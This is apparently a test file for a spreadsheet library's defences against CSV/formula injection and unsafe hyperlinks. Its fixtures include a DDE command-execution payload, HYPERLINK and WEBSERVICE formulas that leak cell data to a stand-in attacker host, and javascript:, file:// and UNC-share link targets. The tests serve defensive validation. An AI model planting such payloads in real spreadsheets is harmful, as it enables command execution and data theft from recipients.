import { describe, expect, it } from 'vitest';
import { type CellValue, type FormulaValue, type FromJsonOptions, Workbook } from '../index.js';
import { captureError } from './helpers/errors.js';

const FORMULA_LIKE_STRINGS = [
  '=1+1',
  "+cmd|' /C calc'!A0",
  '-1+1',
  '@SUM(1)',
  '\t=1+1',
  '=HYPERLINK("http://attacker.example/?"&A1,"click")',
];

const DDE: FormulaValue = { type: 'formula', formula: "cmd|' /C calc'!A0" };

const WEBSERVICE: FormulaValue = {
  type: 'formula',
  formula: 'WEBSERVICE("http://attacker.example/?"&A2)',
  result: { valueType: 'number', numberValue: 20 },
};

function hostileRecords(): Record<string, CellValue>[] {
  return [
    { name: 'alice', amount: 10 },
    { name: DDE, amount: WEBSERVICE },
  ];
}

function reopen(workbook: Workbook): Workbook {
  return Workbook.openBufferSync(workbook.writeBufferSync());
}

describe('fromJSON formulas option', () => {
  it('keeps live formula objects by default', () => {
    const workbook = new Workbook();
    workbook.fromJSON('Sheet1', hostileRecords());

    expect(workbook.getCellValue('Sheet1', 'A3')).toEqual({
      type: 'formula',
      formula: DDE.formula,
    });
    expect(workbook.getCellValue('Sheet1', 'B3')).toMatchObject({
      formula: `_xlfn.${WEBSERVICE.formula}`,
    });
  });

  it("rejects formula objects with formulas: 'reject' before writing anything", () => {
    const workbook = new Workbook();
    workbook.setCellValue('Sheet1', 'A1', 'sentinel');

    const error = captureError(() =>
      workbook.fromJSON('Sheet1', hostileRecords(), { formulas: 'reject' }),
    );

    expect(error).toBeInstanceOf(TypeError);
    expect(error.message).toContain("formulas: 'reject'");
    expect(workbook.getCellValue('Sheet1', 'A1')).toBe('sentinel');
    expect(workbook.getCellValue('Sheet1', 'A2')).toBeNull();

    workbook.fromJSON('Sheet1', [{ name: 'alice', amount: 10 }], { formulas: 'reject' });
    expect(workbook.getCellValue('Sheet1', 'B2')).toBe(10);
  });

  it("stores the formula source as text with formulas: 'text'", () => {
    const workbook = new Workbook();
    workbook.fromJSON('Sheet1', hostileRecords(), { formulas: 'text' });
    const reopened = reopen(workbook);

    expect(reopened.getCellValue('Sheet1', 'A3')).toBe(DDE.formula);
    expect(reopened.getCellValue('Sheet1', 'B3')).toBe(WEBSERVICE.formula);
  });

  it('rejects unknown formulas settings', () => {
    const options: FromJsonOptions = {};
    Reflect.set(options, 'formulas', 'yes');

    expect(() => new Workbook().fromJSON('Sheet1', [{ a: 1 }], options)).toThrow(TypeError);
  });
});

describe('formula-like strings', () => {
  it('stay text on every Node write path', () => {
    const workbook = new Workbook();
    workbook.setSheetData('Sheet1', [FORMULA_LIKE_STRINGS]);
    workbook.setRowValues('Sheet1', 2, 'A', FORMULA_LIKE_STRINGS);
    workbook.setCellValues(
      'Sheet1',
      FORMULA_LIKE_STRINGS.map((value, index) => ({
        cell: `${String.fromCharCode(65 + index)}3`,
        value,
      })),
    );
    FORMULA_LIKE_STRINGS.forEach((value, index) => {
      workbook.setCellValue('Sheet1', `${String.fromCharCode(65 + index)}4`, value);
    });
    workbook.fromJSON(
      'Sheet1',
      [Object.fromEntries(FORMULA_LIKE_STRINGS.map((value, index) => [`k${index}`, value]))],
      { header: false, startCell: 'A5' },
    );

    const reopened = reopen(workbook);

    for (let row = 1; row <= 5; row++) {
      FORMULA_LIKE_STRINGS.forEach((value, index) => {
        const cell = `${String.fromCharCode(65 + index)}${row}`;
        expect(reopened.getCellValue('Sheet1', cell), cell).toBe(value);
      });
    }
  });
});

describe('hyperlink validation', () => {
  const https = { linkType: 'external', target: 'https://example.com' };

  it('rejects invalid references, oversize text, bad email targets, and control characters', () => {
    const workbook = new Workbook();

    const rejected: [string, Parameters<Workbook['setCellHyperlink']>[2], string][] = [
      ['not a cell <x>', https, 'invalid A1 syntax'],
      ['B2:A1', https, 'top-left to bottom-right'],
      ['A1', { linkType: 'external', target: '' }, 'must not be empty'],
      [
        'A1',
        { linkType: 'external', target: `https://example.com/${'a'.repeat(70_000)}` },
        'target exceeds 2084',
      ],
      ['A1', { linkType: 'email', target: 'javascript:alert(1)' }, 'must start with mailto:'],
      ['A1', { linkType: 'external', target: 'https://a.example/\n\tb c' }, 'control characters'],
      ['A1', { ...https, tooltip: 't'.repeat(256) }, 'tooltip exceeds 255'],
      ['A1:XFD1048576', { ...https, display: 'd'.repeat(100_000) }, 'display text exceeds 2084'],
    ];

    for (const [cell, opts, message] of rejected) {
      expect(() => workbook.setCellHyperlink('Sheet1', cell, opts), cell).toThrow(message);
    }

    expect(workbook.getCellHyperlink('Sheet1', 'A1')).toBeNull();

    workbook.setCellHyperlink('Sheet1', 'A1:B2', { ...https, tooltip: 't'.repeat(255) });
    expect(workbook.getCellHyperlink('Sheet1', 'A1:B2')?.target).toBe('https://example.com');

    for (const cell of ['$A$1', 'b2']) {
      workbook.setCellHyperlink('Sheet1', cell, https);
      expect(workbook.getCellHyperlink('Sheet1', cell)?.target, cell).toBe('https://example.com');
    }
  });

  it('applies an opt-in scheme allowlist and keeps the permissive default', () => {
    const workbook = new Workbook();
    const policy = { allowedSchemes: ['http', 'https', 'mailto'] };

    const hostile = [
      'file:///etc/passwd',
      '\\\\attacker.example\\share\\x.xlsx',
      'javascript:alert(1)',
      'ms-excel:ofe|u|http://attacker.example/x.xlsx',
      '../../etc/passwd',
    ];

    for (const target of hostile) {
      expect(() =>
        workbook.setCellHyperlink('Sheet1', 'A1', { linkType: 'external', target }, policy),
      ).toThrow('hyperlink policy');
    }

    expect(() =>
      workbook.setCellHyperlink(
        'Sheet1',
        'A1',
        { linkType: 'internal', target: "'\\\\attacker.example\\share\\[b.xlsx]S'!A1" },
        policy,
      ),
    ).toThrow('hyperlink policy');
    expect(workbook.getCellHyperlink('Sheet1', 'A1')).toBeNull();

    workbook.setCellHyperlink('Sheet1', 'A1', https, policy);
    workbook.setCellHyperlink(
      'Sheet1',
      'A2',
      { linkType: 'email', target: 'mailto:a@example.com' },
      policy,
    );
    workbook.setCellHyperlink('Sheet1', 'A3', { linkType: 'external', target: hostile[0] });
    expect(workbook.getCellHyperlink('Sheet1', 'A1')?.target).toBe('https://example.com');
    expect(workbook.getCellHyperlink('Sheet1', 'A3')?.target).toBe(hostile[0]);
  });
});
